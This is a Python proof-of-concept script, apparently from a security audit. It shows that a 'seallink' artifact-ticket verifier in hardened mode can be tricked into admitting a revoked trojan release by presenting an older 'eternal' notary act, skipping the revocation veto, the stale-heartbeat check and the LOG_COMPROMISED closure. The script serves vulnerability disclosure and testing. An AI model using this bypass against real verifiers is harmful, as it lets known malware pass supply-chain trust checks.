"""PoC-06 (BLOCKER): verify_artifact_ticket hardened mode target:<id>|* veto, LOG_COMPROMISED, and heartbeat_max_blocks bypassed by presenting an eternal 0x04 act from a log-pinned trusted notary."""
from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import _helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def main() -> None:
    chain_d = H.make_chain(tip_height=750000)
    n1 = H.register_actor(chain_d, "id/notary-1", "n1-own", {"notary": H.kp("n1-notary")})
    n2 = H.register_actor(chain_d, "id/notary-2", "n2-own", {"notary": H.kp("n2-notary")})

    l1 = H.LogBuilder(chain_d, n1, "notary", label="gk-l1")
    l2 = H.LogBuilder(chain_d, n2, "notary", label="gk-l2")

    art_digest = H.h32("trojan-release-v1")
    art_id = {"digest": art_digest, "scheme": "sha256"}
    tid = sl.artifact_target_id(art_id)
    dk_target = f"target:{tid}|*"

    # 1. Earlier, N1 issued an eternal 0x04 act (even 'inconclusive'!) for this artifact
    act_n1_eternal = H.make_notary_act(
        n1, artifact_digest=art_digest,
        claims=[{"claim_id": "audit/safe", "verdict": "inconclusive"}],
        lifecycle="eternal",
    )
    tx_n1_04 = H.h32("n1-eternal-0x04-tx")
    opret_04 = sl.encode_opreturn(0x04, sl.content_addr(act_n1_eternal)).hex()
    chain_d["txs"][tx_n1_04] = {
        "block_hash": H.add_block(chain_d, 749200),
        "confirmed_height": 749200,
        "inputs": [],
        "opreturns": [{"script_pubkey_hex": opret_04, "value_sat": 0, "vout": 0}],
        "outputs": {"0": {"script_pubkey_hex": opret_04, "value_sat": 0}},
    }

    # 2. Later, N1 discovers artifact is malware and publishes a target:<tid>|* revocation in its pinned log L1!
    #    (Also L1 heartbeat at 749210 is stale by 790 blocks > heartbeat_max_blocks=10!)
    rev_target = l1.make_revocation(dk_target, state_seq=1)
    l1.denials_kv[dk_target] = sl.content_addr(rev_target)
    l1_cp1, l1_tx1, _ = l1.append_checkpoint(height=749210, batch_entries=[(0x02, rev_target)])

    # 3. N2 (unaware of trojan) notarizes artifact with verdict='pass' in fresh log L2
    act_n2 = H.make_notary_act(
        n2, artifact_digest=art_digest,
        claims=[{"claim_id": "audit/safe", "verdict": "pass"}],
        lifecycle="log_tracked", log_id=l2.log_id,
    )
    l2_cp1, l2_tx1, l2_bp1 = l2.append_checkpoint(height=749999, batch_entries=[(0x01, act_n2)])

    policy = {
        "allow_reinstatement": False,
        "mode": "hardened",
        "quorum_m": 1,
        "required_claims": ["audit/safe"],
        "trusted_notaries": [
            {"heartbeat_max_blocks": 10, "log_id": l1.log_id, "notary_pin": n1["name_pin"]},
            {"heartbeat_max_blocks": 10, "log_id": l2.log_id, "notary_pin": n2["name_pin"]},
        ],
    }
    n2_entry = {
        "act_smt_proof": sl.smt_prove({}, f"act:{sl.object_id(act_n2['payload'])}|*"),
        "batch_proof": l2_bp1[sl.log_entry_digest(0x01, sl.content_addr(act_n2))],
        "checkpoint": l2_cp1,
        "checkpoint_txid": l2_tx1,
        "notary_act": act_n2,
        "target_smt_proof": sl.smt_prove({}, dk_target),
    }

    chain = sv.ChainView(chain_d)
    verifier = H.make_verifier()

    # Baseline: without N1's 0x04 act, hardened mode requires N1's absent_notary_proof and REFUSES!
    ticket_honest = {
        "absent_notary_proofs": [{
            "head_checkpoint": l1_cp1,
            "head_checkpoint_txid": l1_tx1,
            "log_id": l1.log_id,
            "target_smt_proof": sl.smt_prove(l1.denials_kv, dk_target),
            "target_state_record": rev_target,
        }],
        "artifact_identity": art_id,
        "genesis": H.GENESIS_MAIN,
        "network": "main",
        "notarizations": [n2_entry],
        "target_sha256": tid,
        "type": "seallink-ticket/1",
    }
    r_honest = verifier.verify_artifact_ticket(ticket_honest, policy, chain, journal=H.make_journal("poc06-honest"))
    print("Baseline hardened ticket with absent_notary_proof:", r_honest)
    assert r_honest.verdict == "REFUSE" and r_honest.refusal_code == "ARTIFACT_POLICY_DENIED"

    # ATTACK 1: Include N1's eternal 0x04 act (inconclusive!) and OMIT absent_notary_proofs!
    ticket_bypass = {
        "artifact_identity": art_id,
        "genesis": H.GENESIS_MAIN,
        "network": "main",
        "notarizations": [
            {"anchor_txid": tx_n1_04, "notary_act": act_n1_eternal},
            n2_entry,
        ],
        "target_sha256": tid,
        "type": "seallink-ticket/1",
    }
    r_bypass = verifier.verify_artifact_ticket(ticket_bypass, policy, chain, journal=H.make_journal("poc06-bypass1"))
    print("Hardened mode bypass (target: veto + stale heartbeat skipped):", r_bypass)
    assert r_bypass.verdict == "ADMIT", f"Expected hardened bypass ADMIT, got {r_bypass}"

    # ATTACK 2: Even when N1's pinned log L1 is PERMANENTLY CLOSED (LOG_COMPROMISED) in journal!
    j_comp = H.make_journal("poc06-comp")
    j_comp.record_closure({"log_id": l1.log_id, "role": "notary", "subject_kind": "log"}, "LOG_COMPROMISED", observed_at=H.BASE_NOW)
    r_bypass_comp = verifier.verify_artifact_ticket(ticket_bypass, policy, chain, journal=j_comp)
    print("Hardened mode bypass even when L1 is LOG_COMPROMISED in journal:", r_bypass_comp)
    assert r_bypass_comp.verdict == "ADMIT", f"Expected LOG_COMPROMISED bypass ADMIT, got {r_bypass_comp}"
    print("POC-06 CONFIRMED: Presenting an eternal 0x04 act from a log-pinned trusted notary completely bypasses hardened-mode target: veto, LOG_COMPROMISED, and heartbeat_max_blocks!")


if __name__ == "__main__":
    main()
